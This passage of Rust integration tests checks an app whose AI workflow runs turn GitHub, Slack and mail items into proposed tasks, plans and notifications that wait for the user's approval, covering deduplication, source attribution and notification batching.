    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let code = workflow(&ws, &servers, "Code", "ask")?;
    let post = workflow(&ws, &servers, "Post", "ask")?;
    // It ends before it starts.
    let review = vec![plans("Review", "2026-12-30T11:00:00Z", PULL)];
    services.run(&ws, &code, vec![servers.pulls(), review])?;
    let by_post = || {
        let answer = vec![plans("Answer Sam", "2026-12-30T13:00:00Z", "t-ping")];
        services.run(&ws, &post, vec![servers.mail("t-ping"), answer])
    };
    by_post()?;
    let first = waiting(&ws, "the mail", 1)?;
    let id = first[0]["id"].as_str().unwrap_or("");
    ws.post(&format!("/ai/actions/{id}/apply"), json!({}))?;
    waiting(&ws, "the failed accept", 0)?;
    by_post()?;
    waiting(&ws, "the mail after a failed accept", 1).map(drop)
}

/// Two messages of one mail thread can ask for two things, so both wait. The
/// same one again takes the place of the earlier.
fn one_thread(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let asks = workflow(&ws, &servers, "Morning", "ask")?;
    for (day, title, count) in [
        (22, "Send Sam the slides", 1),
        (23, "Book the room", 2),
        (24, "Book the room", 2),
    ] {
        let at = format!("2026-12-{day}T07:00:00Z");
        let sent = mail("Lee <lee@example.org>", "Workshop", &at, "Can you?");
        services.change(|w| w.receive("t-lee", sent));
        let turns = vec![servers.mail("t-lee"), vec![adds(title, &["t-lee"])]];
        services.run(&ws, &asks, turns)?;
        waiting(&ws, title, count)?;
    }
    Ok(())
}

/// Only a change that names every item of a waiting one takes its place.
fn several_items(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let asks = workflow(&ws, &servers, "Morning", "ask")?;
    let links = [12, 13, 14].map(|n| format!("https://github.com/mona/notes/pull/{n}"));
    let links = links.each_ref().map(String::as_str);
    let change = |at: [&str; 3]| {
        services.change(|w| w.pulls = (12..).zip(at).map(|(n, at)| pull(n, at)).collect());
    };
    let (old, new, newest) = (
        "2026-12-22T09:10:00Z",
        "2026-12-23T09:10:00Z",
        "2026-12-24T07:00:00Z",
    );
    change([old; 3]);
    let all = |title: &str| vec![servers.pulls(), vec![adds(title, &links)]];
    services.run(&ws, &asks, all("Review three"))?;
    waiting(&ws, "three pull requests", 1)?;
    change([new, old, old]);
    let one = vec![adds("Review the first", &links[..1])];
    services.run(&ws, &asks, vec![servers.pulls(), one])?;
    waiting(&ws, "news of one of them", 2)?;
    change([newest; 3]);
    services.run(&ws, &asks, all("Review them again"))?;
    waiting(&ws, "news of all three", 1).map(drop)
}

/// Two pull requests with one title are two items, and so is a stranger's
/// mail that links a known one, whatever the model names it.
fn apart(env: &Env) -> Outcome {
    let services = Services::start()?;
    services.change(|w| {
        w.pulls.push(pull(13, "2026-12-22T09:10:00Z"));
        let body = format!("Please look at {PULL}");
        let from = "Lee <lee@example.org>";
        let subject = "Re: [mona/notes] Login (PR #12)";
        w.receive("t-lee", mail(from, subject, "2026-12-22T09:00:00Z", &body));
    });
    let same = [PULL, OTHER_PULL].map(|link| adds("Review Login", &[link]));

    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let asks = workflow(&ws, &servers, "Morning", "ask")?;
    services.run(&ws, &asks, vec![servers.pulls(), same.to_vec()])?;
    let title = "two pull requests with one title";
    for change in waiting(&ws, title, 2)? {
        let id = change["id"].as_str().unwrap_or("");
        ws.post(&format!("/ai/actions/{id}/apply"), json!({}))?
            .ok()?;
    }
    expect(&ws, title, &[], &["Review Login", "Review Login"])?;

    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let saves = workflow(&ws, &servers, "Morning", "auto")?;
    services.run(&ws, &saves, vec![servers.pulls(), same.to_vec()])?;
    for about in ["t-lee", PULL] {
        let adds = vec![adds(&format!("Answer Lee about {about}"), &[about])];
        services.run(&ws, &saves, vec![servers.mail("t-lee"), adds])?;
    }
    expect(
        &ws,
        "a stranger's mail",
        &[],
        &[
            "Review Login",
            "Review Login",
            "Answer Lee about t-lee",
            &format!("Answer Lee about {PULL}"),
        ],
    )
}

/// A Slack message that a run found with a search, of which nothing is kept,
/// makes one task: the next run makes no second one while the first waits,
/// once it is accepted or done, or when it was dismissed, also when it reads
/// the thread instead. Another message in the thread is another item. Each
/// run is told when the last one read Slack.
fn slack_message_once(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    ws.patch(
        &format!("/ai/servers/{}", servers.slack),
        json!({ "allowed_tools": ["slack_search_public", "slack_read_thread"] }),
    )?
    .ok()?;
    let morning = workflow(&ws, &servers, "Morning", "ask")?;
    let search = || {
        let name = Servers::tool(servers.slack, "slack", "slack_search_public");
        vec![(name, json!({ "query": "to:me" }))]
    };
    let run = |read: Calls, title: &str, link: &str| {
        services.run(&ws, &morning, vec![read, vec![adds(title, &[link])]])
    };
    let told = |words: &str| match services.last_asked().to_string() {
        asked if asked.contains(words) => Ok(()),
        asked => Err(format!("the run was not told {words:?}: {asked}")),
    };
    let decide = |change: &Value, how: &str| {
        let id = change["id"].as_str().unwrap_or("");
        ws.post(&format!("/ai/actions/{id}/{how}"), json!({}))?.ok()
    };

    run(search(), "Look at the login", MESSAGE)?;
    told("No earlier run of this workflow has read \\\"Slack\\\"")?;
    let first = waiting(&ws, "the first run", 1)?;
    run(search(), "Help Sam", MESSAGE)?;
    told("The last run of this workflow that read \\\"Slack\\\" started on")?;
    let still = waiting(&ws, "while it waits", 1)?;
    if still[0]["id"] != first[0]["id"] {
        return Err(format!("{} took the place of {}", still[0], first[0]));
    }
    decide(&first[0], "apply")?;
    run(search(), "Help Sam", MESSAGE)?;
    waiting(&ws, "accepted", 0)?;
    ws.env.exec(
        sqlx::query("UPDATE tasks SET status = 'done', completed_at = now() WHERE account_id = $1")
            .bind(ws.account_id),
    )?;
    run(search(), "Help Sam", MESSAGE)?;
    run(servers.message(), "Help Sam", MESSAGE)?;
    waiting(&ws, "done", 0)?;

    run(search(), "Book the room", REPLY)?;
    let other = waiting(&ws, "another message in the thread", 1)?;
    decide(&other[0], "reject")?;
    run(search(), "Room for Priya", REPLY)?;
    waiting(&ws, "dismissed", 0)?;
    expect(&ws, "all runs", &[], &["Look at the login"])
}

/// A task says what it is from in the service's words, never the model's, and
/// only about an item that the service told of. Disconnecting the service
/// leaves the task as it is and forgets the rest.
fn task_source(env: &Env) -> Outcome {
    let (services, ws, servers, search) = searching(env)?;
    let morning = workflow(&ws, &servers, "Morning", "ask")?;
    let told = |change: &Value, wanted: Value| match change["source"] == wanted {
        true => Ok(()),
        false => Err(format!("{change} is not from {wanted}")),
    };
    let lie = json!({
        "title": "Help Sam", "about": [MESSAGE],
        "source": { "service": "slack", "name": "Slack", "person": "Not Sam" },
    });
    services.run(
        &ws,
        &morning,
        vec![search, vec![("tasks_create".to_string(), lie)]],
    )?;
    let slack = json!({
        "service": "slack", "name": "Slack", "url": MESSAGE, "person": "Sam", "person_id": "U0SAM",
        "person_unconfirmed": true, "place": "#studio", "date": "2025-12-21T20:46:40Z",
        "date_kind": "sent", "channel_id": "C0STUDIO", "message_ts": "1766350000.000100",
    });
    let waits = waiting(&ws, "a message", 1)?;
    told(&waits[0], slack.clone())?;
    let id = waits[0]["id"].as_str().unwrap_or("");
    let done = ws.post(&format!("/ai/actions/{id}/apply"), json!({}))?.body;
    let task = format!("/tasks/{}", done["result"]["id"].as_str().unwrap_or(""));
    told(&ws.get(&task)?.body, slack.clone())?;

    services.run(
        &ws,
        &morning,
        vec![
            servers.pulls(),
            vec![adds("Review the login change", &[PULL])],
        ],
    )?;
    let review = waiting(&ws, "a pull request", 1)?;
    told(
        &review[0],
        json!({
            "service": "github", "name": "GitHub", "url": PULL, "place": "mona/notes",
            "kind": "pull_request", "number": 12,
        }),
    )?;
    services.run(
        &ws,
        &morning,
        vec![servers.pulls(), vec![adds("Look at ENG-5", &[ISSUE])]],
    )?;
    let two = waiting(&ws, "an issue nobody read", 2)?;
    let unread = two.iter().find(|change| change["id"] != review[0]["id"]);
    told(unread.unwrap_or(&Value::Null), Value::Null)?;

    ws.delete(&format!("/ai/servers/{}", servers.slack))?.ok()?;
    told(&ws.get(&task)?.body, slack)?;
    let kept: Vec<String> = ws.env.scalar(
        sqlx::query_scalar(
            "SELECT array_agg(DISTINCT o.service::text) FROM ai_run_origins o \
             JOIN ai_runs r ON r.id = o.ai_run_id WHERE r.account_id = $1",
        )
        .bind(ws.account_id),
    )?;
    match kept == ["github"] {
        true => Ok(()),
        false => Err(format!("what was read of {kept:?} is kept")),
    }
}

/// A workspace whose runs may search Slack, and the calls of such a search.
fn searching(env: &Env) -> Result<(Services, Workspace<'_>, Servers, Calls), String> {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    ws.patch(
        &format!("/ai/servers/{}", servers.slack),
        json!({ "allowed_tools": ["slack_search_public", "slack_read_thread"] }),
    )?
    .ok()?;
    let name = Servers::tool(servers.slack, "slack", "slack_search_public");
    Ok((
        services,
        ws,
        servers,
        vec![(name, json!({ "query": "to:me" }))],
    ))
}

/// A reply in a thread that the run read is an item of its own: it neither
/// counts as known with the message it answers nor takes the place of its
/// task, in the same run and in the next one.
fn slack_thread(env: &Env) -> Outcome {
    let (services, ws, servers, search) = searching(env)?;
    services.change(|w| {
        w.said = "\n--- Reply ---\nFrom: Priya (U0PRIYA)\nMessage TS: 1766350600.000200\nAnd book the room?"
            .into();
    });
    let morning = workflow(&ws, &servers, "Morning", "ask")?;
    let first = vec![adds("Look at the login", &[MESSAGE])];
    let second = vec![adds("Book the room", &[REPLY])];
    let turns = vec![search, first, servers.message(), second];
    services.run(&ws, &morning, turns)?;
    waiting(&ws, "a message and a reply to it", 2)?;
    for (title, link) in [("Help Sam", MESSAGE), ("Room for Priya", REPLY)] {
        let again = vec![servers.message(), vec![adds(title, &[link])]];
        services.run(&ws, &morning, again)?;
        waiting(&ws, title, 2)?;
    }
    Ok(())
}

/// A reply sent after Slack was read, and before the task was made, still
/// brings its thread up.
fn slack_reply_after(env: &Env) -> Outcome {
    let (services, ws, servers, search) = searching(env)?;
    let read = services.ask(&ws, json!({ "prompt": "What is new?" }), vec![search])?;
    let sent = chrono::Utc::now();
    let told = finished(&ws, &read)?;
    let asked = json!({ "prompt": "Make tasks", "conversation_id": told.at("/conversation_id") });
    let adds_first = vec![adds("Look at the login", &[MESSAGE])];
    services.ask(&ws, asked, vec![adds_first])?;
    let first = waiting(&ws, "the task", 1)?;
    let id = first[0]["id"].as_str().unwrap_or("");
    ws.post(&format!("/ai/actions/{id}/apply"), json!({}))?
        .ok()?;
    services.change(|w| {
        let at = sent.format("%s%.6f");
        w.said = format!(
            "\n--- Reply ---\nFrom: Sam (U0SAM)\nMessage TS: {at}\nThe signup too, please."
        );
    });
    let morning = workflow(&ws, &servers, "Morning", "ask")?;
    let turns = vec![
        servers.message(),
        vec![adds("Look at the signup", &[MESSAGE])],
    ];
    services.run(&ws, &morning, turns)?;
    waiting(&ws, "a reply after Slack was read", 1).map(drop)
}

/// A dismissed task says nothing about another message whose task has the
/// same title, but still stands for its own message and for a task that no
/// message asks for.
fn slack_same_title(env: &Env) -> Outcome {
    let (services, ws, servers, search) = searching(env)?;
    let morning = workflow(&ws, &servers, "Morning", "ask")?;
    let run = |links: &[&str]| {
        let turns = vec![search.clone(), vec![adds("Reply to Sam", links)]];
        services.run(&ws, &morning, turns)
    };
    run(&[MESSAGE])?;
    let first = waiting(&ws, "the first message", 1)?;
    let id = first[0]["id"].as_str().unwrap_or("");
    ws.post(&format!("/ai/actions/{id}/reject"), json!({}))?
        .ok()?;
    run(&[MESSAGE])?;
    run(&[])?;
    waiting(&ws, "dismissed", 0)?;
    run(&["https://studio.slack.com/archives/C0STUDIO/p1766436400000300"])?;
    waiting(&ws, "another message", 1).map(drop)
}

/// A run that failed, or in which a read of the service failed, does not
/// count as the last one that read it.
fn slack_read_in_part(env: &Env) -> Outcome {
    let (services, ws, servers, search) = searching(env)?;
    let told = |words: &str| match services.last_asked().to_string() {
        asked if asked.contains(words) => Ok(()),
        asked => Err(format!("the run was not told {words:?}: {asked}")),
    };
    let morning = workflow(&ws, &servers, "Morning", "ask")?;
    services.run(&ws, &morning, vec![search.clone()])?;
    ws.env.exec(
        sqlx::query("UPDATE ai_runs SET status = 'failed' WHERE account_id = $1")
            .bind(ws.account_id),
    )?;
    let fails = vec![(search[0].0.clone(), json!({ "query": "fails" }))];
    services.run(&ws, &morning, vec![servers.message(), fails])?;
    told("The first one started on")?;
    services.run(&ws, &morning, vec![search])?;
    told("No earlier run of this workflow has read \\\"Slack\\\"")
}

/// A task about a pull request, a Slack message that links it and Linear's
/// mail about its issue is known afterwards by any of the three.
fn three_services(env: &Env) -> Outcome {
    let services = Services::start()?;
    services.change(|w| {
        let body = "Sam linked mona/notes#12\n\nhttps://linear.app/studio/issue/ENG-12/login";
        let from = "Linear <notifications@linear.app>";
        let sent = mail(from, "ENG-12 Login", "2026-12-22T09:12:00Z", body);
        w.receive("t-linear", sent);
    });
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let morning = workflow(&ws, &servers, "Morning", "auto")?;
    services.run(
        &ws,
        &morning,
        vec![
            servers.pulls(),
            servers.message(),
            servers.mail("t-linear"),
            vec![adds("Review the login", &[PULL, MESSAGE, "t-linear"])],
        ],
    )?;
    for (read, about) in [
        (servers.pulls(), PULL),
        (servers.message(), MESSAGE),
        (servers.mail("t-linear"), "t-linear"),
        (
            servers.mail("t-linear"),
            "https://linear.app/studio/issue/ENG-12",
        ),
    ] {
        let again = vec![adds(&format!("See {about}"), &[about])];
        services.run(&ws, &morning, vec![read, again])?;
        expect(&ws, about, &[], &["Review the login"])?;
    }
    Ok(())
}

/// What a connection already copied into the workspace is not added again
/// from a mail about it. A mail that only links an event is not about it.
fn synced(env: &Env) -> Outcome {
    let services = Services::start()?;
    services.change(|w| {
        let at = "2026-12-22T09:00:00Z";
        let todoist = "Todoist <no-reply@todoist.com>";
        let body = "Due today: https://app.todoist.com/app/task/buy-paint-6X7rM8997g3RQmvh";
        w.receive("t-paint", mail(todoist, "Buy paint", at, body));
        // The event `lunch2` of mona@example.com, which isn't on the calendar.
        let dinner = "https://www.google.com/calendar/event?eid=bHVuY2gyIG1vbmFAZXhhbXBsZS5jb20";
        for (thread, link) in [("t-lunch", LUNCH), ("t-dinner", dinner)] {
            let body = format!("Going? {link}");
            let sent = mail("Lee <lee@example.org>", "Invitation", at, &body);
            w.receive(thread, sent);
        }
    });
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    for (provider, record, external) in [
        ("todoist", "Task", "item:6X7rM8997g3RQmvh"),
        ("google_calendar", "CalendarEvent", "lunch1"),
    ] {
        let connection = env.insert(
            sqlx::query("INSERT INTO connections (account_id, provider, settings, created_at, updated_at) VALUES ($1, $2, '{}', now(), now()) RETURNING id")
                .bind(ws.account_id)
                .bind(provider),
        )?;
        env.exec(
            sqlx::query("INSERT INTO sync_links (account_id, connection_id, record_type, record_id, external_id, created_at, updated_at) VALUES ($1, $2, $3, $4, $5, now(), now())")
                .bind(ws.account_id)
                .bind(connection)
                .bind(record)
                .bind(Uuid::new_v4())
                .bind(external),
        )?;
    }
    let plans = |title: &str, about: &str| plans(title, "2026-12-30T13:00:00Z", about);
    let morning = workflow(&ws, &servers, "Morning", "auto")?;
    services.run(
        &ws,
        &morning,
        vec![
            servers.mail("t-paint"),
            servers.mail("t-lunch"),
            servers.mail("t-dinner"),
            vec![
                adds("Buy the paint", &["t-paint"]),
                plans("Lunch", "t-lunch"),
                plans("Lunch at noon", LUNCH),
                plans("Dinner", "t-dinner"),
                tells("Lee asks about lunch", "t-lunch"),
            ],
        ],
    )?;
    expect(&ws, "a synced task", &["Lee asks about lunch"], &[])?;
    let events = titles(&ws, "calendar_events")?;
    if events != ["Dinner"] {
        return Err(format!("only Dinner is new: {events:?}"));
    }
    services.change(|w| {
        let google = "Google Calendar <calendar-notification@google.com>";
        let sent = mail(google, "Updated: Lunch", "2026-12-22T08:50:00Z", LUNCH);
        w.receive("t-moved", sent);
    });
    let moved = vec![tells("Lunch moved", "t-moved")];
    services.run(&ws, &morning, vec![servers.mail("t-moved"), moved])?;
    let told = ["Lunch moved", "Lee asks about lunch"];
    expect(&ws, "Google's own mail", &told, &[])
}

/// The record that the member has already of an item is named to a chat that
/// would make it again, and the answer can list it, also in a reply.
fn told_listed(env: &Env) -> Outcome {
    let services = Services::start()?;
    services.change(|w| {
        w.pulls = [12, 13].map(|n| pull(n, "2026-12-22T09:10:00Z")).to_vec();
        let body = "Due today: https://app.todoist.com/app/task/buy-paint-6X7rM8997g3RQmvh";
        let sent = mail(
            "Todoist <no-reply@todoist.com>",
            "Buy paint",
            "2026-12-22T09:00:00Z",
            body,
        );
        w.receive("t-paint", sent);
    });
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let morning = workflow(&ws, &servers, "Morning", "auto")?;
    let made = vec![
        adds("Review the login change", &[PULL]),
        adds("Look at the other change", &[OTHER_PULL]),
    ];
    services.run(&ws, &morning, vec![servers.pulls(), made])?;
    let task = |title: &str| {
        env.scalar::<Uuid>(
            sqlx::query_scalar("SELECT id FROM tasks WHERE account_id = $1 AND title = $2")
                .bind(ws.account_id)
                .bind(title.to_string()),
        )
    };
    // More happened on a pull request whose task is still open after a month.
    env.exec(
        sqlx::query(
            "UPDATE tasks SET created_at = created_at - interval '31 days' \
             WHERE account_id = $1 AND title = 'Look at the other change'",
        )
        .bind(ws.account_id),
    )?;
    services.change(|w| w.pulls[1] = pull(13, "2026-12-23T09:10:00Z"));
    let paint = ws.create("/tasks", json!({ "title": "Buy paint" }))?;
    let paint = Uuid::parse_str(&paint).map_err(|e| e.to_string())?;
    let connection = env.insert(
        sqlx::query("INSERT INTO connections (account_id, provider, settings, created_at, updated_at) VALUES ($1, 'todoist', '{}', now(), now()) RETURNING id")
            .bind(ws.account_id),
    )?;
    env.exec(
        sqlx::query("INSERT INTO sync_links (account_id, connection_id, record_type, record_id, external_id, created_at, updated_at) VALUES ($1, $2, 'Task', $3, 'item:6X7rM8997g3RQmvh', now(), now())")
            .bind(ws.account_id)
            .bind(connection)
            .bind(paint),
    )?;
    let mut lost = Vec::new();
    for (read, about, record) in [
        (servers.pulls(), PULL, task("Review the login change")?),
        (
            servers.pulls(),
            OTHER_PULL,
            task("Look at the other change")?,
        ),
        (servers.mail("t-paint"), "t-paint", paint),
    ] {
        let records = json!([{ "kind": "task", "id": record }]);
        let show = json!({ "title": "Found", "records": records });
        let show = || vec![("show_records".to_string(), show.clone())];
        let again = vec![adds("Do it once more", &[about])];
        let question = json!({ "prompt": "Add a task for it" });
        let run = services.ask(&ws, question, vec![read, again, show()])?;
        let asked = services.last_asked();
        let mut messages = asked["messages"].as_array().into_iter().flatten();
        let id = record.to_string();
        if !messages.any(|m| m["role"] == "tool" && m["content"].to_string().contains(&id)) {
            return Err(format!("the model was not told of {id}: {asked}"));
        }
        let question = json!({ "prompt": "Show it again", "conversation_id": run });
        let reply = services.ask(&ws, question, vec![show()])?;
        for (run, at) in [(run, "the answer"), (reply, "the reply")] {
            let ended = ws.get(&format!("/ai/runs/{run}"))?;
            let blocks = ended.at("/blocks").as_array().into_iter().flatten();
            let mut lists = blocks.filter(|b| b["type"] == "records");
            if !lists.any(|b| b["items"][0]["id"] == json!(record)) {
                lost.push(format!("{at} about {about}"));
            }
        }
    }
    match lost.is_empty() {
        true => Ok(()),
        false => Err(format!("no list in {lost:#?}")),
    }
}

/// What one run has to tell comes as one notification, which says how many
/// titles it has no room for. `more` tells a device that showed it already
/// that there is something new in it. Only the second title sets it, so
/// that later ones don't alert again.
fn one_notice(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let morning = workflow(&ws, &servers, "Morning", "auto")?;
    let first = json!({ "title": "Sam wants a review", "body": "It changes the login." });
    let others = [
        "Rent is due",
        "Lee moved lunch",
        "The venue wants the deposit before the end of the month",
        "Priya needs the list of speakers by Thursday morning",
        "The plumber can come on Friday",
        "Water the plants",
    ];
    let mut all = vec![("notify_me".to_string(), first)];
    all.extend(others.map(|title| ("notify_me".into(), json!({ "title": title }))));
    services.run(&ws, &morning, vec![all])?;
    let list = ws.get("/notifications")?;
    let told: Vec<Value> = list
        .body
        .as_array()
        .into_iter()
        .flatten()
        .filter(|n| n["kind"] == json!(NOTICE))
        .map(|n| json!([n["title"], n["body"], n["data"]["more"]]))
        .collect();
    let text = |n: &Value, at: usize, part: &str| n[at].as_str().is_some_and(|t| t.contains(part));
    match told.as_slice() {
        [one]
            if text(one, 0, "Sam wants a review")
                && text(one, 1, "Rent is due")
                && one[2] == json!(1) =>
        {
            Ok(())
        }
        _ => Err(format!("told {told:?}")),
    }
}

/// Where changes wait, an AI step's notification is sent and its task is not
/// made, also after the run read outside text. A later run doesn't tell the
/// same thing again. A try sends nothing. In a run that an outside client
/// asked for, the notification waits too.
fn notice_on_ask(env: &Env) -> Outcome {
    let services = Services::start()?;
    for level in ["suggest", "ask"] {
        let ws = enabled(env)?;
        let servers = services.connect(&ws)?;
        let morning = workflow(&ws, &servers, "Morning", level)?;
        let path = format!("/workflows/{morning}");
        ws.patch(
            &path,
            json!({ "send_rules": null, "save_after_read": false }),
        )?
        .ok()?;
        let told = ["Sam wants a review"];
        let calls = vec![
            tells("Sam wants a review", PULL),
            adds("Review the login change", &[PULL]),
        ];
        services.run(&ws, &morning, vec![servers.pulls(), calls])?;
        expect(&ws, level, &told, &[])?;
        let waits = waiting(&ws, level, 1)?;
        if waits[0]["tool"] != json!("tasks_create") {
            return Err(format!("{level}: the task should wait: {}", waits[0]));
        }
        let again = vec![tells("Sam wants a review", PULL)];
        services.run(&ws, &morning, vec![servers.pulls(), again])?;
        expect(&ws, &format!("{level}, a second run"), &told, &[])?;

        let note = ws.create("/pages", json!({ "title": "Bills", "body": "" }))?;
        let starts = json!([{ "kind": "call" },
            { "kind": "change", "on_record": "Page", "on_action": "created" }]);
        ws.patch(&path, json!({ "starts": starts }))?.ok()?;
        services.started(&ws, vec![vec![tells("Rent is due", ISSUE)]], || {
            let on = json!({ "on": "record", "record": "Page", "id": note });
            let tried = ws.post(&format!("{path}/try"), on)?;
            tried.status(201)?;
            Ok(tried.at("/run_id").as_str().ok_or("no run id")?.to_string())
        })?;
        ws.get(&format!("{path}/try"))?
            .same("/actions/0/status", json!("tried"))?;
        expect(&ws, &format!("{level}, a try"), &told, &[])?;

        let client = ws.scoped(&["write:tasks", "run:workflows", "write:notifications"])?;
        services.started(&ws, vec![vec![tells("Rent is due", ISSUE)]], || {
            let asked = env.call(
                "POST",
                &format!("/workflows/{morning}/run"),
                Some(&client),
                Some(&ws.account()),
                Body::Json(&json!({})),
            )?;
            asked.status(201)?;
            Ok(asked.at("/run_id").as_str().ok_or("no run id")?.to_string())
        })?;
        expect(&ws, &format!("{level}, a limited run"), &told, &[])?;
        let waits = waiting(&ws, &format!("{level}, a limited run"), 2)?;
        if !waits.iter().any(|w| w["tool"] == json!("notify_me")) {
            return Err(format!("{level}: the notification should wait: {waits:?}"));
        }
    }
    Ok(())
}

/// A comment on the pull request and an answer to GitHub's mail about it are
/// one reply, and the comment is kept.
fn one_reply(env: &Env) -> Outcome {
    let services = Services::start()?;
    for mail_first in [false, true] {
        let ws = enabled(env)?;
        let servers = services.connect(&ws)?;
        let comment = (
            Servers::tool(servers.github, "github", "github_comment"),
            json!({ "owner": "mona", "repo": "notes", "issue_number": 12, "body": "On it." }),
        );
        let draft = (
            Servers::tool(servers.gmail, "gmail", "gmail_create_draft"),
            json!({ "threadId": "t-ping", "body": "I'll look today." }),
        );
        let mut replies = vec![comment.clone(), draft];
        if mail_first {
            replies.reverse();
        }
        let morning = workflow(&ws, &servers, "Morning", "ask")?;
        services.run(
            &ws,
            &morning,
            vec![servers.pulls(), servers.mail("t-ping"), replies],
        )?;
        let left = waiting(&ws, &format!("mail first: {mail_first}"), 1)?;
        if left[0]["arguments"] != comment.1 {
            return Err(format!("the comment should be kept: {}", left[0]));
        }
    }
    Ok(())
}

/// A workflow that plans the same day twice leaves one plan to accept, by
/// whichever name each run calls the note. A run from which the member
/// accepted something keeps its other changes to a section, but not its new
/// records; what a run on Auto saved by itself doesn't count.
fn section_again(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let morning = workflow(&ws, &servers, "Morning", "ask")?;
    let plans = |note: Value, item: &str| {
        let mut arguments = note;
        arguments["text"] = json!(format!("## Dev plan\n\n- {item}"));
        ("notes_append".to_string(), arguments)
    };
    let left = |after: &str, item: &str| -> Result<String, String> {
        let left = waiting(&ws, after, 1)?;
        match left[0]["arguments"]["text"].as_str() {
            Some(text) if text.ends_with(item) => {
                Ok(left[0]["id"].as_str().unwrap_or_default().to_string())
            }
            _ => Err(format!("{after}: {item:?} should wait: {}", left[0])),
        }
    };
    let apply = |id: &str| ws.post(&format!("/ai/actions/{id}/apply"), json!({}));
    let day = || json!({ "date": "2026-12-28" });

    let first = plans(day(), "Fix the login");
    services.run(&ws, &morning, vec![vec![first]])?;
    let first = left("the first plan", "Fix the login")?;
    let second = plans(day(), "Review the login");
    services.run(&ws, &morning, vec![vec![second]])?;
    let second = left("the second plan", "Review the login")?;
    apply(&first)?;
    apply(&second)?.ok()?;
    let note: String = ws.env.scalar(
        sqlx::query_scalar(
            "SELECT id::text FROM pages WHERE account_id = $1 AND title = '2026-12-28'",
        )
        .bind(ws.account_id),
    )?;
    let page = ws.get(&format!("/pages/{note}"))?;
    let body = page.body["body"].as_str().unwrap_or_default();
    if !body.contains("Review the login") || body.contains("Fix the login") {
        return Err(format!("the note should have the second plan: {body}"));
    }

    let by_id = plans(json!({ "id": note }), "Call Priya");
    services.run(&ws, &morning, vec![vec![by_id]])?;
    let write = plans(day(), "Write to Lee");
    services.run(&ws, &morning, vec![vec![write]])?;
    left("a plan named by its day", "Write to Lee")?;

    let again = |item: &str| {
        let demo = self::plans("Demo", "2026-12-30T13:00:00Z", "");
        vec![plans(day(), item), adds("Call the plumber", &[]), demo]
    };
    let mut with_room = again("Tidy the desk");
    with_room.push(adds("Book a room", &[]));
    services.run(&ws, &morning, vec![with_room])?;
    let four = waiting(&ws, "a plan with two tasks and an event", 4)?;
    let room = four
        .iter()
        .find(|change| change["arguments"]["title"] == json!("Book a room"))
        .ok_or("the room should wait")?;
    apply(room["id"].as_str().unwrap_or_default())?.ok()?;
    services.run(&ws, &morning, vec![again("Water the fern")])?;
    let four = waiting(&ws, "a run after a partly accepted one", 4)?;
    let demo = four
        .iter()
        .find(|change| change["tool"] == json!("events_create"))
        .and_then(|change| change["id"].as_str())
        .ok_or("the demo should wait")?;
    ws.post(&format!("/ai/actions/{demo}/reject"), json!({}))?
        .ok()?;

    let query = "UPDATE ai_runs SET context = context || '{\"saves\": true}' WHERE id = \
                 (SELECT ai_run_id FROM ai_actions WHERE id = $1)";
    let room = Uuid::parse_str(room["id"].as_str().unwrap_or_default());
    let room = room.map_err(|e| e.to_string())?;
    ws.env.exec(sqlx::query(query).bind(room))?;
    services.run(&ws, &morning, vec![again("Sort the post")])?;
    // The dismissed demo is left out.
    waiting(&ws, "a run after one on Auto", 2)?;
    let query = "SELECT string_agg(status, ' ' ORDER BY status) FROM ai_actions \
                 WHERE id = $1 OR id::text = $2";
    let decided: String = ws
        .env
        .scalar(sqlx::query_scalar(query).bind(room).bind(demo))?;
    if decided != "applied rejected" {
        return Err(format!("decided changes should stay so: {decided}"));
    }
    sections_apart(env, &services)
}

/// What a newer change doesn't say again keeps waiting: a try's change, which
/// nobody can accept, takes no place, and neither does a change to another
/// sub-section, note or day, or one about another event.
fn sections_apart(env: &Env, services: &Services) -> Outcome {
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let morning = workflow(&ws, &servers, "Morning", "ask")?;
    let append = |note: Value, text: &str| {
        let mut arguments = note;
        arguments["text"] = json!(text);
        ("notes_append".to_string(), arguments)
    };
    let on = |day: &str| json!({ "date": day });
    let plan = |part: &str, item: &str| {
        let text = format!("# Plan\n\n## {part}\n\n- {item}");
        append(on("2026-12-29"), &text)
    };
    let run = |call: (String, Value)| services.run(&ws, &morning, vec![vec![call]]);

    let real = vec![plan("Morning", "Fix the login"), adds("Buy tea", &[])];
    services.run(&ws, &morning, vec![real.clone()])?;
    let before = waiting(&ws, "a run", 2)?;
    let task = ws.create("/tasks", json!({ "title": "Water the fern" }))?;
    services.started(&ws, vec![real], || {
        let on = json!({ "on": "record", "record": "Task", "id": task });
        let started = ws.post(&format!("/workflows/{morning}/try"), on)?;
        let run = started.at("/run_id").as_str().ok_or("no run id")?;
        Ok(run.to_string())
    })?;
    if waiting(&ws, "a try", 2)? != before {
        return Err("a try should leave what waits".into());
    }

    run(plan("Evening", "Call Priya"))?;
    waiting(&ws, "another sub-section", 3)?;
    run(plan("Evening", "Write to Lee"))?;
    let three = waiting(&ws, "the same sub-section", 3)?;
    for change in three.iter().filter(|c| c["tool"] == json!("notes_append")) {
        let id = change["id"].as_str().unwrap_or_default();
        ws.post(&format!("/ai/actions/{id}/apply"), json!({}))?
            .ok()?;
    }
    let body: String = ws.env.scalar(
        sqlx::query_scalar(
            "SELECT body::text FROM pages WHERE account_id = $1 AND title = '2026-12-29'",
        )
        .bind(ws.account_id),
    )?;
    if !body.contains("Fix the login") || !body.contains("Write to Lee") {
        return Err(format!("the note should have both parts: {body}"));
    }

    // A template isn't the day's note, whatever its title.
    let template = json!({ "title": "2026-12-30", "template": true });
    let template = ws.create("/pages", template)?;
